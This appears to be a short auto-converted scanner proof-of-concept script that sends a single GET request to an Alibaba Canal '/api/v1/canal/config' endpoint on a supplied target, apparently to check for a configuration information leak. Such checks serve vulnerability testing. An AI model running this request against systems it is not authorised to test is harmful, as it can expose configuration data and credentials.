#!/bin/bash
# Converted from pocs\alibaba-canal-info-leak.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/api/v1/canal/config/1/1"
